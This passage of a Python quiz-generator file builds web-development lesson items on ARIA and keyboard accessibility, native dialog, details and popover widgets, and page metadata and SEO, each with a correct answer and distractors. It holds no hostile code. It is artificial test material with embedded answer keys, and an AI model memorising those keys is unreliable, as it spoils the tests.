        variant = i % 4
        if variant == 0:
            code = ("<div role=\"tablist\">\n"
                    "  <button role=\"tab\" aria-selected=\"true\">One</button>\n"
                    "  <button role=\"tab\" aria-selected=\"false\" "
                    "tabindex=\"-1\">Two</button>\n</div>")
            correct, wrong = ("Tabs pattern: arrow keys move between tabs, Tab enters/leaves tablist",
                              ["Tab key moves between every tab as the pattern",
                               "Invalid roles", "Mouse only"])
            expl = "Roving tabindex in composite widgets."
        elif variant == 1:
            code = ("<button id=\"open\">Open dialog</button>\n"
                    "<dialog id=\"dlg\"><button>Close</button></dialog>\n"
                    "<!-- showModal() called -->")
            correct, wrong = ("Focus moves into modal, trapped inside, Esc closes, focus returns",
                              ["Focus stays behind modal",
                               "Tab escapes to page",
                               "No keyboard support"])
            expl = "Native modal dialog focus behavior."
        elif variant == 2:
            code = ("<a href=\"/page\" tabindex=\"5\">Link</a>\n"
                    "<button>Action</button>")
            correct, wrong = ("Link tabs before button despite DOM order (positive tabindex) — anti-pattern",
                              ["DOM order preserved", "Link not focusable",
                               "Invalid tabindex"])
            expl = "Positive tabindex disrupts natural order."
        else:
            code = ("<div onclick=\"submit()\" style=\"cursor:pointer\">"
                    "Submit</div>")
            correct, wrong = ("Not keyboard focusable/operable; use a real button",
                              ["Focusable by default", "Button semantics implied",
                               "Enter key works"])
            expl = "Div click handlers exclude keyboard users."
        code, correct, wrong, expl = _vary(code, correct, wrong, expl, i)
        b.output(L, "out-keyboard", code, correct, D(correct, wrong),
                 expl, "Keyboard interaction patterns.", df(idx, i + 1),
                 text="What is the keyboard behavior?")
    # -- mc: ARIA facts
    rows = [
        ("First rule of ARIA", "use native HTML elements before ARIA roles",
         ["add roles everywhere", "ARIA replaces semantics",
          "avoid HTML"]),
        ("aria-label", "provides accessible name overriding content",
         ["visible label", "tooltip", "description"]),
        ("aria-labelledby", "names element by referencing other elements",
         ["describes element", "labels form only",
          "hides element"]),
        ("aria-describedby (description reference)",
         "points to element(s) whose text describes this one",
         ["names element", "validates field",
          "expands element"]),
        ("aria-hidden=\"true\"", "removes element from accessibility tree",
         ["hides visually", "disables element",
          "makes focusable"]),
        ("role=\"button\"", "button semantics; keyboard handling still manual on div",
         ["full native behavior", "submit behavior",
          "link behavior"]),
        ("tabindex=\"0\"", "focusable in natural tab order",
         ["first in tab order", "not focusable",
          "programmatic only"]),
        ("tabindex=\"-1\"", "focusable programmatically, not via Tab",
         ["first tab stop", "removed from DOM",
          "invalid"]),
    ]
    for i, (term, correct, wrong) in enumerate(rows):
        b.mc(L, "mc-aria-facts", f"{term} means…", correct, wrong,
             f"{term}: {correct}.", "ARIA vocabulary.", df(idx, i))
    # -- mc pick
    goals = [
        ("icon-only close button",
         "<button aria-label=\"Close\">×</button>",
         ["<button>×</button> unlabeled", "<div onclick>×</div>",
          "<button title=\"Close\">×</button> as name"]),
        ("disclosure menu button",
         "<button aria-expanded=\"false\" aria-controls=\"menu\">Menu</button>",
         ["<div role=button>Menu</div> without states",
          "<a href=\"#\">Menu</a> as disclosure",
          "<button aria-pressed>Menu</button>"]),
        ("live status updates",
         "aria-live=\"polite\" region for status messages",
         ["role=alert for every keystroke",
          "Title attribute updates", "Focus stealing on update"]),
        ("custom checkbox",
         "Native input type=checkbox styled, before custom role=checkbox",
         ["div role=checkbox without keyboard",
          "span with click", "button aria-pressed as checkbox always"]),
        ("modal dialog",
         "Native dialog showModal with labelledby and focus management",
         ["div overlay without focus trap",
          "alert()", "New page always"]),
        ("tabs interface",
         "tablist/tab/tabpanel roles with arrow-key roving tabindex",
         ["Buttons with Tab through all as tabs pattern",
          "Links styled as tabs without semantics as complete pattern",
          "Select element"]),
        ("decorative icon beside text",
         "aria-hidden=\"true\" on icon, text provides name",
         ["aria-label on icon duplicating text",
          "alt text repeating label", "role=img with label duplicating"]),
        ("skip link",
         "First focusable link to #main, visible on focus",
         ["display:none link", "Footer link",
          "Button with JS scroll only"]),
    ]
    for i, (goal, correct, wrong) in enumerate(goals):
        b.mc(L, "mc-pick-aria", f"Best approach for {goal}?", correct,
             wrong, f"The approach: {correct}.",
             "Native first, ARIA to fill gaps.", df(idx, i + 3))
    # -- mc facts 2
    b.facts(L, "mc-a11y-facts", [
        ("Focus visible requirement:",
         "keyboard focus indicator must be visible; don't remove outline without replacement",
         ["outline none is fine", "hover replaces focus",
          "focus only for links"]),
        ("Color contrast (WCAG AA text):",
         "4.5:1 for normal text, 3:1 for large text",
         ["2:1", "7:1 for all AA", "no requirement"]),
        ("Touch target guidance:",
         "at least about 24px (AA minimum) and preferably 44px",
         ["any size", "text height", "1px"]),
        ("aria-live polite versus assertive:",
         "polite waits for pause; assertive interrupts (alerts)",
         ["identical", "assertive is default",
          "polite interrupts"]),
        ("Landmarks + headings + labels together provide…",
         "multiple navigation strategies for AT users",
         ["redundancy to remove", "SEO only",
          "visual layout"]),
        ("Motion/animation accessibility:",
         "respect prefers-reduced-motion; avoid flashing content",
         ["more animation", "autoplay always",
          "parallax required"]),
        ("Language of page (lang) affects…",
         "screen reader pronunciation and hyphenation",
         ["layout", "colors", "validation"]),
        ("Keyboard trap is…",
         "focus can't leave a component by keyboard (except modal by design with Esc)",
         ["modal dialog", "tab order",
          "skip link"]),
    ])
    # -- scenarios
    b.scenarios(L, "mc-scenarios", [
        ("Custom dropdown built from divs is mouse-only. Fix path?",
         "Use native select or implement listbox pattern fully (roles, arrows, typeahead, Esc)",
         ["Add tabindex=0 only", "Add cursor pointer",
          "aria-label the div"]),
        ("Focus outline removed for aesthetics. Restore with…",
         ":focus-visible styled outline meeting contrast",
         ["Hover styles", "No indicator",
          "Title attribute"]),
        ("Toast notifications missed by screen readers. Add…",
         "aria-live region announcing status",
         ["role=alert on every toast including minor",
          "Focus each toast", "Color flash"]),
        ("Icon buttons announced as 'button' only. Fix?",
         "aria-label each icon button",
         ["Title attribute", "Alt on svg only as name",
          "Remove buttons"]),
        ("Tab order jumps around page due to positive tabindex. Fix?",
         "Remove positive tabindex; fix DOM order",
         ["Add more tabindex values", "tabindex=-1 everything",
          "JavaScript focus manager for all"]),
        ("Modal opens but focus stays behind. Fix?",
         "Move focus into dialog, trap Tab, return focus on close (native dialog helps)",
         ["aria-hidden the modal", "z-index",
          "Autofocus body"]),
        ("Voice control users can't activate 'Save' button named 'Save document now' via aria-label mismatch. Principle?",
         "Label in name: accessible name should contain visible text",
         ["Longer aria-label", "Remove visible text",
          "Title attribute"]),
    ])
    # -- tf
    b.truths(L, "tf-aria", [
        ("Native elements beat ARIA roles when available.", True,
         "First rule of ARIA.", "Native first.", 2),
        ("tabindex=0 adds element to natural tab order.", True,
         "Focusable in sequence.", "Natural order.", 2),
        ("Positive tabindex is recommended for ordering.", False,
         "Anti-pattern; fix DOM order.", "Avoid positive.", 3),
        ("aria-hidden removes from accessibility tree.", True,
         "Hidden from AT, may still show visually.", "AT-hidden.", 2),
        ("aria-label overrides element content for naming.", True,
         "Name computation precedence.", "Label overrides.", 3),
        ("role=button on div gives keyboard behavior automatically.", False,
         "Handlers manual.", "Manual keyboard.", 3),
        ("Focus indicator must be visible.", True,
         "WCAG focus visible.", "Visible focus.", 2),
        ("aria-live regions announce dynamic updates.", True,
         "Live region announcements.", "Announce updates.", 2),
    ])
    # -- bug
    bugs = [
        ("<div role=\"button\" onclick=\"save()\">Save</div>",
         "Use <button>Save</button> (native focus/keyboard)",
         ["Add tabindex=0 as complete fix", "Add cursor pointer",
          "Quote Save"],
         "Custom button without keyboard.", "Native button."),
        ("<button aria-label=\"Close\">Close dialog</button> /* voice control mismatch */",
         "Accessible name should contain visible text: aria-label=\"Close dialog\" or drop aria-label",
         ["Remove visible text", "Add title",
          "Quote Close"],
         "Label-in-name violation.", "Name contains label."),
        ("<a href=\"/x\" tabindex=\"3\">Link</a><button>Action</button>",
         "Remove positive tabindex; use DOM order",
         ["Set button tabindex=4 as ordering system",
          "Quote Link", "Remove href"],
         "Positive tabindex anti-pattern.", "Natural order."),
        ("<div aria-hidden=\"true\"><button>Hidden action</button></div>",
         "Focusable content inside aria-hidden is a serious issue; remove aria-hidden or the focusable",
         ["Add tabindex=-1 as complete fix", "Quote action",
          "Hide visually too as complete fix"],
         "Focusable in hidden tree.", "No focusable hidden."),
        ("*:focus { outline: none; }",
         "Provide a visible :focus-visible indicator instead",
         ["Hover styles replace focus", "Remove focusability",
          "Quote none"],
         "Invisible focus.", "Visible focus."),
        ("<button aria-expanded=\"false\" aria-controls=\"menu\">Menu</button><div id=\"menu\" hidden>...</div>",
         "Nothing is wrong; disclosure pattern (JS toggles expanded/hidden)",
         ["aria-expanded invalid on button", "hidden invalid",
          "Menu must be nav"],
         "Valid disclosure.", "Verify before fixing."),
        ("<span role=\"checkbox\" aria-checked=\"true\">Agree</span> /* no tabindex/key handler */",
         "Use native checkbox, or add tabindex=0 and Space key handling",
         ["Add cursor pointer", "Quote Agree",
          "aria-checked alone suffices"],
         "Custom widget incomplete.", "Native checkbox."),
        ("<div role=\"alert\">Saved</div> /* for every minor status */",
         "Use aria-live=polite status for minor updates; alert is assertive",
         ["Remove live region", "Focus the div",
          "Quote Saved"],
         "Assertive overuse.", "Polite status."),
    ]
    for i, (code, correct, wrong, expl, hint) in enumerate(bugs):
        b.bug(L, "bug-fix", "What is the fix for this HTML?", code,
              correct, wrong, expl, hint, df(idx, i + 5))


def lesson12(b, L):
    idx = 11
    # -- output: details/dialog/template behavior
    for i in range(9):
        variant = i % 4
        if variant == 0:
            code = ("<details>\n  <summary>Shipping info</summary>\n"
                    "  <p>Ships in 2 days.</p>\n</details>")
            correct, wrong = ("Collapsed disclosure; summary is the toggle",
                              ["Expanded by default", "Modal",
                               "Invalid without JS"])
            expl = "details collapsed unless open attribute."
        elif variant == 1:
            code = ("<details open>\n  <summary>FAQ</summary>\n"
                    "  <p>Answer</p>\n</details>")
            correct, wrong = ("Expanded by default due to open attribute",
                              ["Collapsed", "Always open, can't close",
                               "Invalid attribute"])
            expl = "open attribute expands details/dialog."
        elif variant == 2:
            code = ("<dialog id=\"dlg\">\n  <p>Hello</p>\n"
                    "  <form method=\"dialog\"><button>Close</button>"
                    "</form>\n</dialog>\n"
                    "<!-- dlg.showModal() called -->")
            correct, wrong = ("Modal dialog with backdrop; form method=dialog closes it",
                              ["Non-modal popup", "Always visible",
                               "Invalid form method"])
            expl = "showModal + method=dialog pattern."
        else:
            code = ("<template id=\"card-tpl\">\n"
                    "  <article class=\"card\"><h3></h3></article>\n"
                    "</template>")
            correct, wrong = ("Inert content not rendered until cloned by JS",
                              ["Rendered card on page",
                               "Hidden but focusable content",
                               "Invalid element"])
            expl = "template content is inert."
        code, correct, wrong, expl = _vary(code, correct, wrong, expl, i)
        b.output(L, "out-native-widgets", code, correct,
                 D(correct, wrong), expl, "Native widget behavior.",
                 df(idx, i), text="What happens?")
    # -- output: dialog show vs showModal
    for i in range(8):
        variant = i % 4
        if variant == 0:
            code = "<dialog id=\"dlg\">Hi</dialog>"
            text = "dlg.show() is called. What happens?"
            correct, wrong = ("Non-modal dialog; page behind remains interactive, no backdrop",
                              ["Modal with backdrop", "Hidden",
                               "Focus trapped"])
            expl = "show() is non-modal."
        elif variant == 1:
            code = "<dialog id=\"dlg\">Hi</dialog>"
            text = "dlg.showModal() is called. What happens?"
            correct, wrong = ("Modal: backdrop, focus trapped, Esc closes, rest inert",
                              ["Non-modal", "No Esc handling",
                               "Page behind interactive"])
            expl = "showModal() modal behavior."
        elif variant == 2:
            code = ("<dialog open>\n  <p>Notice</p>\n</dialog>")
            text = "What happens?"
            correct, wrong = ("Dialog rendered open (non-modal via attribute)",
                              ["Modal with backdrop", "Hidden until JS",
                               "Invalid attribute"])
            expl = "open attribute shows dialog non-modally."
        else:
            code = ("<button popovertarget=\"menu\">Menu</button>\n"
                    "<div id=\"menu\" popover>Links</div>")
            text = "What happens when the button is clicked?"
            correct, wrong = ("Popover toggles without JS; light-dismiss and top layer",
                              ["Modal dialog", "Invalid attributes",
                               "Requires dialog element"])
            expl = "Popover API declarative toggling."
        code, correct, wrong, expl = _vary(code, correct, wrong, expl, i)
        if i >= 4:
            text = text.replace("dlg.", "modal.")
        b.output(L, "out-dialog-modes", code, correct, D(correct, wrong),
                 expl, "Dialog modes.", df(idx, i + 2),
                 text=text)
    # -- output: summary/template details
    for i in range(8):
        variant = i % 4
        if variant == 0:
            code = ("<details>\n  <p>Content first</p>\n"
                    "  <summary>Toggle</summary>\n</details>")
            correct, wrong = ("Summary should be first child; otherwise browser uses default 'Details' label behavior may vary",
                              ["Perfect structure", "Invalid details",
                               "Summary hidden"])
            expl = "summary must be first child."
        elif variant == 1:
            code = ("<details name=\"faq\">\n  <summary>Q1</summary>"
                    "<p>A1</p>\n</details>\n"
                    "<details name=\"faq\">\n  <summary>Q2</summary>"
                    "<p>A2</p>\n</details>")
            correct, wrong = ("Exclusive accordion: opening one closes the other (name group)",
                              ["Both always open", "Invalid name attribute",
                               "Radio behavior for forms"])
            expl = "Named details groups form exclusive accordions."
        elif variant == 2:
            code = ("const tpl = document.getElementById('row');\n"
                    "const clone = tpl.content.cloneNode(true);")
            correct, wrong = ("Clones template content for insertion into DOM",
                              ["Moves template into page",
                               "Renders template in place",
                               "Invalid API"])
            expl = "template.content cloning."
        else:
            code = ("<slot name=\"title\">Fallback title</slot>\n"
                    "<!-- inside shadow DOM template -->")
            correct, wrong = ("Slot projects light DOM content; fallback shows if none assigned",
                              ["Title element", "Invalid slot",
                               "Heading landmark"])
            expl = "Shadow DOM slot projection."
        code, correct, wrong, expl = _vary(code, correct, wrong, expl, i)
        b.output(L, "out-widget-details", code, correct,
                 D(correct, wrong), expl, "Widget internals.",
                 df(idx, i + 4), text="What is the result?")
    # -- output: popover / invoker
    for i in range(8):
        variant = i % 4
        if variant == 0:
            code = ("<button popovertarget=\"tip\">Info</button>\n"
                    "<div id=\"tip\" popover=\"auto\">Help text</div>")
            correct, wrong = ("Auto popover: light dismiss on outside click/Esc",
                              ["Modal dialog", "Always visible",
                               "Requires JS toggle"])
            expl = "popover=auto light dismiss."
        elif variant == 1:
            code = ("<div id=\"toast\" popover=\"manual\">Saved</div>")
            correct, wrong = ("Manual popover: stays until explicitly hidden",
                              ["Light dismiss", "Modal",
                               "Invalid value"])
            expl = "popover=manual explicit control."
        elif variant == 2:
            code = ("dialog::backdrop { background: rgb(0 0 0 / 0.5); }")
            correct, wrong = ("Styles the modal backdrop layer",
                              ["Styles page background", "Invalid pseudo",
                               "Styles dialog border"])
            expl = "::backdrop pseudo-element."
        else:
            code = ("<dialog id=\"d\" aria-labelledby=\"d-title\">\n"
                    "  <h2 id=\"d-title\">Confirm</h2>\n</dialog>")
            correct, wrong = ("Dialog accessible name from its heading",
                              ["Unlabeled dialog", "Heading becomes banner",
                               "Invalid aria"])
            expl = "Label dialogs by heading."
        code, correct, wrong, expl = _vary(code, correct, wrong, expl, i)
        b.output(L, "out-popover", code, correct, D(correct, wrong),
                 expl, "Top layer widgets.", df(idx, i + 1),
                 text="What is the result?")
    # -- mc: widget facts
    rows = [
        ("<details>", "disclosure widget, collapsed unless open",
         ["modal dialog", "dropdown menu element",
          "template"]),
        ("<summary>", "toggle label, first child of details",
         ["table caption", "heading", "button element"]),
        ("<dialog>", "dialog box; showModal for modal behavior",
         ["alert box always modal", "tooltip",
          "section"]),
        ("showModal()", "opens modal dialog with backdrop and focus trap",
         ["non-modal open", "closes dialog",
          "shows popover"]),
        ("form method=\"dialog\"", "closes the containing dialog on submit",
         ["submits to server", "validates form",
          "opens dialog"]),
        ("<template>", "inert markup cloned by JS",
         ["hidden rendered content", "server template required",
          "style block"]),
        ("popover attribute", "top-layer popover with light dismiss (auto)",
         ["tooltip title", "modal dialog",
          "dropdown select"]),
        ("::backdrop", "styles modal dialog backdrop",
         ["page background", "dialog border",
          "scrollbar"]),
    ]
    for i, (term, correct, wrong) in enumerate(rows):
        b.mc(L, "mc-widget-facts", f"{term} means…", correct, wrong,
             f"{term}: {correct}.", "Native widget vocabulary.",
             df(idx, i))
    # -- mc pick
    goals = [
        ("FAQ accordion",
         "<details> with <summary> per question (name group for exclusive)",
         ["divs with click handlers", "dialog per question",
          "select element"]),
        ("confirmation modal",
         "<dialog> with showModal, labelledby, focus management",
         ["div overlay without trap", "alert()",
          "popover manual as modal"]),
        ("tooltip/menu popover",
         "popover attribute with popovertarget button",
         ["dialog showModal for tooltip", "title attribute only",
          "hover div only"]),
        ("reusable card markup in JS",
         "<template> cloned per item",
         ["Hidden div cloned", "innerHTML string only as best practice",
          "iframe"]),
        ("non-modal notification panel",
         "popover manual or dialog show() with close control",
         ["showModal", "details", "select"]),
        ("disclosure navigation submenu",
         "button aria-expanded controlling submenu (or details in simple cases)",
         ["hover-only menu", "div onclick",
          "link to #"]),
        ("closing dialog without JS",
         "form method=\"dialog\" with button",
         ["a href=#", "div onclick", "input reset"]),
        ("exclusive accordion",
         "details elements sharing a name attribute",
         ["radio inputs hack only", "dialog group",
          "select"]),
    ]
    for i, (goal, correct, wrong) in enumerate(goals):
        b.mc(L, "mc-pick-widget", f"Best native element for {goal}?",
             correct, wrong, f"The element is: {correct}.",
             "Native widgets first.", df(idx, i + 3))
    # -- mc facts 2
    b.facts(L, "mc-widget-advanced", [
        ("Esc key in modal dialog…",
         "closes it (cancel event) by default",
         ["does nothing", "submits form", "minimizes"]),
        ("Focus in showModal dialog…",
         "moves into dialog and is trapped; returns to invoker on close",
         ["stays behind", "lost to body", "cycles page"]),
        ("details toggle event…",
         "fires when open state changes",
         ["on hover", "on summary focus only",
          "never"]),
        ("template content scripts/images…",
         "inert: not executed/loaded until cloned into document",
         ["execute immediately", "preload always",
          "render hidden"]),
        ("Top layer elements (modal dialog, popover)…",
         "render above all z-index stacking contexts",
         ["respect z-index", "clip by overflow",
          "need !important"]),
        ("Dialog returnValue…",
         "set from form method=dialog button value",
         ["server response", "input value always",
          "invalid property"]),
        ("Popover auto light dismiss…",
         "outside click or Esc closes it",
         ["never closes", "modal trap",
          "form submit"]),
        ("Summary element semantics…",
         "button-like toggle with expanded state conveyed",
         ["heading", "link", "caption"]),
    ])
    # -- scenarios
    b.scenarios(L, "mc-scenarios", [
        ("Custom modal div traps no focus and Esc does nothing. Replace "
         "with…",
         "Native dialog showModal with labelledby and close handling",
         ["More z-index", "aria-hidden page manually as complete fix",
          "Popover manual as modal"]),
        ("FAQ accordion built with divs and JS. Simplify with…",
         "details/summary (name group if exclusive)",
         ["dialog per FAQ", "select element",
          "table"]),
        ("Menu popover needs light dismiss and top layer. Use…",
         "popover=auto with popovertarget",
         ["dialog showModal", "details",
          "hover div"]),
        ("Template content images loading eagerly despite inert. Expectation?",
         "Template resources don't load until cloned into document",
         ["Preload always", "Render hidden",
          "Execute scripts"]),
        ("Dialog opened with open attribute but expected modal. Fix?",
         "Call showModal() via JS; open attribute is non-modal",
         ["Add backdrop CSS only", "z-index",
          "aria-modal alone as complete behavior"]),
        ("Summary styled but keyboard focus invisible. Fix?",
         "Visible focus style on summary",
         ["Remove summary", "tabindex on details",
          "outline none"]),
        ("Nested interactive elements inside summary cause confusion. "
         "Guidance?",
         "Keep summary content simple; avoid nested links/buttons",
         ["Nest buttons freely", "Use div summary",
          "Remove summary"]),
    ])
    # -- tf
    b.truths(L, "tf-widgets", [
        ("details is collapsed by default.", True,
         "open attribute expands.", "Collapsed default.", 2),
        ("summary must be first child of details.", True,
         "Toggle label position.", "First child.", 2),
        ("showModal creates a modal with backdrop.", True,
         "Top layer modal.", "Modal behavior.", 2),
        ("template content renders immediately.", False,
         "Inert until cloned.", "Inert template.", 2),
        ("form method=dialog closes the dialog.", True,
         "Native close mechanism.", "Dialog form.", 3),
        ("popover auto light-dismisses.", True,
         "Outside click/Esc closes.", "Light dismiss.", 3),
        ("Esc closes modal dialog by default.", True,
         "Cancel event.", "Esc closes.", 2),
        ("dialog open attribute makes it modal.", False,
         "Non-modal when open via attribute.", "Attribute non-modal.", 3),
    ])
    # -- bug
    bugs = [
        ("<details><p>Content</p><summary>Toggle</summary></details>",
         "Move summary to first child",
         ["Remove details", "Quote Toggle", "Add open"],
         "Summary position.", "Summary first."),
        ("<dialog id=\"d\">Hi</dialog><button onclick=\"d.show()\">Open</button> /* expected modal */",
         "Use showModal() for modal behavior",
         ["Add backdrop div as complete fix", "Quote Hi",
          "Add open attribute"],
         "show versus showModal.", "Modal method."),
        ("<template><img src=\"x.jpg\" alt=\"X\"></template> /* expected visible image */",
         "Template is inert; clone it into DOM or use img directly",
         ["Add open to template", "Quote X", "Remove template tags as complete fix"],
         "Inert template.", "Clone to render."),
        ("<button popovertarget=\"menu\">Menu</button><div id=\"menu\">Links</div>",
         "Add popover attribute to the menu element",
         ["Add dialog element", "Quote Menu", "Add hidden"],
         "Missing popover attribute.", "Popover target."),
        ("<dialog><form><button>Close</button></form></dialog> /* submits/reloads */",
         "Use form method=\"dialog\" for close button",
         ["type=button with no handler as close",
          "Quote Close", "Remove form"],
         "Dialog close form.", "method=dialog."),
        ("<details open><summary>FAQ</summary><p>Answer</p></details>",
         "Nothing is wrong; expanded disclosure",
         ["open invalid", "summary must be heading",
          "p invalid in details"],
         "Valid details.", "Verify before fixing."),
        ("<div role=\"dialog\" aria-modal=\"true\">...</div> /* no focus trap */",
         "Use native dialog showModal or implement full focus management",
         ["Add z-index", "Quote text", "aria-modal alone suffices"],
         "Fake modal.", "Native dialog."),
        ("<summary>Toggle</summary><p>Content</p> /* summary outside details */",
         "Wrap in details element",
         ["Use button summary", "Quote Toggle",
          "Add open"],
         "Summary needs details parent.", "Details wrapper."),
    ]
    for i, (code, correct, wrong, expl, hint) in enumerate(bugs):
        b.bug(L, "bug-fix", "What is the fix for this HTML?", code,
              correct, wrong, expl, hint, df(idx, i + 5))


def lesson13(b, L):
    idx = 12
    # -- output: metadata interpretation
    for i in range(9):
        variant = i % 4
        if variant == 0:
            code = ("<head>\n  <title>Best Shoes | Shop</title>\n"
                    "  <meta name=\"description\" "
                    "content=\"Comfortable running shoes.\">\n</head>")
            correct, wrong = ("Title for tab/search result; description may be used as snippet",
                              ["Description is heading", "Title renders in page",
                               "Invalid meta"])
            expl = "Title/description metadata."
        elif variant == 1:
            code = ("<link rel=\"canonical\" "
                    "href=\"https://example.com/shoes\">")
            correct, wrong = ("Declares preferred URL for duplicate variants",
                              ["Redirects browsers", "Stylesheet",
                               "Sitemap entry"])
            expl = "Canonical URL signal."
        elif variant == 2:
            code = ("<meta name=\"robots\" content=\"noindex, nofollow\">")
            correct, wrong = ("Asks crawlers not to index page or follow its links",
                              ["Blocks all bots technically",
                               "Hides page from users", "Invalid robots"])
            expl = "Robots meta directives (advisory)."
        else:
            code = ("<meta property=\"og:title\" content=\"Best Shoes\">\n"
                    "<meta property=\"og:image\" "
                    "content=\"https://example.com/shoe.jpg\">\n"
                    "<meta property=\"og:type\" content=\"product\">")
            correct, wrong = ("Open Graph card data for social sharing previews",
                              ["Search ranking tags", "Browser tab title",
                               "Structured data price"])
            expl = "Open Graph metadata."
        code, correct, wrong, expl = _vary(code, correct, wrong, expl, i)
        b.output(L, "out-metadata", code, correct, D(correct, wrong),
                 expl, "Metadata purpose.", df(idx, i),
                 text="What does this metadata do?")
    # -- output: head essentials
    for i in range(8):
        variant = i % 4
        if variant == 0:
            code = ("<meta charset=\"utf-8\">\n"
                    "<meta name=\"viewport\" "
                    "content=\"width=device-width, initial-scale=1\">")
            correct, wrong = ("UTF-8 encoding plus responsive viewport scaling",
                              ["SEO tags", "Invalid meta pair",
                               "Desktop-only layout"])
            expl = "Charset + viewport essentials."
        elif variant == 1:
            code = ("<link rel=\"icon\" href=\"/favicon.svg\" "
                    "type=\"image/svg+xml\">\n"
                    "<link rel=\"manifest\" href=\"/manifest.json\">")
            correct, wrong = ("Favicon plus web app manifest for installability",
                              ["Stylesheets", "Canonical URLs",
                               "Preloads"])
            expl = "Icon/manifest links."
        elif variant == 2:
            code = ("<link rel=\"alternate\" hreflang=\"ar\" "
                    "href=\"https://example.com/ar/\">\n"
                    "<link rel=\"alternate\" hreflang=\"en\" "
                    "href=\"https://example.com/en/\">")
            correct, wrong = ("Language/region variants for search engines",
                              ["Stylesheet alternates", "Redirects",
                               "Canonical duplicates to remove"])
            expl = "hreflang alternates."
        else:
            code = ("<script type=\"application/ld+json\">\n"
                    "{\"@type\":\"Product\",\"name\":\"Shoe\"}\n</script>")
            correct, wrong = ("Structured data describing page content for rich results",
                              ["Executable app script", "Meta description",
                               "Invalid script type"])
            expl = "JSON-LD structured data."
        code, correct, wrong, expl = _vary(code, correct, wrong, expl, i)
        b.output(L, "out-head-essentials", code, correct,
                 D(correct, wrong), expl, "Head metadata.", df(idx, i + 2),
                 text="What does this do?")
    # -- output: SEO structure
    for i in range(8):
        variant = i % 4
        if variant == 0:
            code = ("<h1>Running Shoes</h1>\n"
                    "<h2>Trail Shoes</h2>\n"
                    "<a href=\"/trail\">Trail running shoes guide</a>")
            correct, wrong = ("Descriptive heading and anchor text signal topic",
                              ["Keyword stuffing required",
                               "Links need click here text",
                               "Invalid heading order"])
            expl = "Descriptive structure/anchors."
        elif variant == 1:
            code = ("<a href=\"/shoes\">click here</a>\n"
                    "<a href=\"/hats\">click here</a>")
            correct, wrong = ("Uninformative anchor text for users and search",
                              ["Ideal SEO anchors", "Invalid links",
                               "Screen reader friendly"])
            expl = "Anchor text should describe destination."
        elif variant == 2:
            code = ("<img src=\"shoe.jpg\" alt=\"Red trail running shoe\">")
            correct, wrong = ("Alt text serves accessibility and image search context",
                              ["Alt is keyword stuffing slot",
                               "Invalid alt", "Alt replaces title"])
            expl = "Alt text dual purpose."
        else:
            code = ("<meta name=\"keywords\" "
                    "content=\"shoes, running, trail\">")
            correct, wrong = ("Legacy keywords meta ignored by major search engines",
                              ["Key ranking factor", "Required meta",
                               "Social card data"])
            expl = "Keywords meta is obsolete for SEO."
        code, correct, wrong, expl = _vary(code, correct, wrong, expl, i)
        b.output(L, "out-seo-structure", code, correct,
                 D(correct, wrong), expl, "SEO structure signals.",
                 df(idx, i + 4), text="What is the SEO assessment?")
    # -- output: social cards
    for i in range(8):
        variant = i % 4
        if variant == 0:
            code = ("<meta name=\"twitter:card\" "
                    "content=\"summary_large_image\">\n"
                    "<meta name=\"twitter:title\" content=\"Best Shoes\">")
            correct, wrong = ("Twitter/X card type and title for sharing preview",
                              ["Open Graph product", "Search snippet",
                               "Invalid meta"])
            expl = "Twitter card metadata."
        elif variant == 1:
            code = ("<meta property=\"og:url\" "
                    "content=\"https://example.com/shoes\">\n"
                    "<meta property=\"og:description\" "
                    "content=\"Comfortable shoes.\">")
            correct, wrong = ("Canonical share URL and description for OG preview",
                              ["Redirect URL", "Browser history",
                               "Sitemap"])
            expl = "OG url/description."
        elif variant == 2:
            code = ("<title>Home</title> /* on every page of site */")
            correct, wrong = ("Duplicate generic titles hurt search results and tabs",
                              ["Ideal consistency", "Required title",
                               "Invalid title"])
            expl = "Unique descriptive titles per page."
        else:
            code = ("<link rel=\"canonical\" href=\"/shoes?utm=x\"> "
                    "/* relative canonical with tracking param */")
            correct, wrong = ("Canonical should be absolute clean preferred URL",
                              ["Perfect canonical", "Canonical must match current URL always",
                               "Invalid link"])
            expl = "Absolute canonical without tracking params."
        code, correct, wrong, expl = _vary(code, correct, wrong, expl, i)
        b.output(L, "out-social-cards", code, correct, D(correct, wrong),
                 expl, "Sharing metadata.", df(idx, i + 1),
                 text="What is the assessment?")
    # -- mc: metadata facts
    rows = [
        ("<title>", "page title for tab, history, search result",
         ["page heading", "meta description", "favicon"]),
        ("meta description", "summary that may appear as search snippet",
         ["ranking keyword list", "page heading",
          "social image"]),
        ("rel=canonical", "preferred URL among duplicates",
         ["redirect", "stylesheet", "sitemap"]),
        ("og:image", "preview image for social sharing",
         ["favicon", "hero image", "structured data"]),
        ("meta robots noindex", "request not to index the page",
         ["block access", "hide from users", "nofollow all"]),
        ("hreflang", "language/region alternate URLs",
         ["translation widget", "charset", "canonical"]),
        ("JSON-LD", "structured data for rich results",
         ["app JavaScript", "meta tags", "sitemap"]),
        ("meta viewport", "responsive scaling on mobile",
         ["SEO ranking tag", "window size",
          "zoom disable requirement"]),
    ]
    for i, (term, correct, wrong) in enumerate(rows):
        b.mc(L, "mc-meta-facts", f"{term} means…", correct, wrong,
             f"{term}: {correct}.", "Metadata vocabulary.", df(idx, i))
    # -- mc pick
    goals = [
        ("product page title",
         "Unique descriptive title: Product Name | Brand",
         ["Home on all pages", "Keyword list title",
          "Empty title"]),
        ("duplicate URLs with tracking params",
         "Canonical to clean preferred URL",
         ["Robots noindex all variants as only fix",
          "Redirect via meta refresh", "Duplicate content is fine"]),
        ("social share preview image",
         "og:image absolute URL with suitable dimensions",
         ["Favicon as og image", "Relative og image as reliable",
          "Alt text only"]),
        ("multilingual site SEO",
         "hreflang alternates plus lang attributes",
         ["Auto-translate widget only", "Canonical all to English",
          "Keywords meta per language"]),
        ("rich result eligibility",
         "Accurate JSON-LD structured data matching visible content",
         ["Hidden structured data contradicting page",
          "Keywords meta", "Meta refresh"]),
        ("staging site indexing prevention",
         "Authentication/IP restriction; noindex as backup (robots.txt alone doesn't prevent indexing of known URLs)",
         ["Robots.txt disallow guarantees no index",
          "Meta keywords", "Canonical to production as complete staging protection"]),
        ("image search + accessibility",
         "Descriptive alt text and file names, surrounding context",
         ["Keyword-stuffed alt", "Empty alt on informative images",
          "Title attribute only"]),
        ("internal linking",
         "Descriptive anchor text linking related pages",
         ["click here anchors", "Image links without alt",
          "Footer link farm"]),
    ]
    for i, (goal, correct, wrong) in enumerate(goals):
        b.mc(L, "mc-pick-seo", f"Best approach for {goal}?", correct,
             wrong, f"The approach: {correct}.",
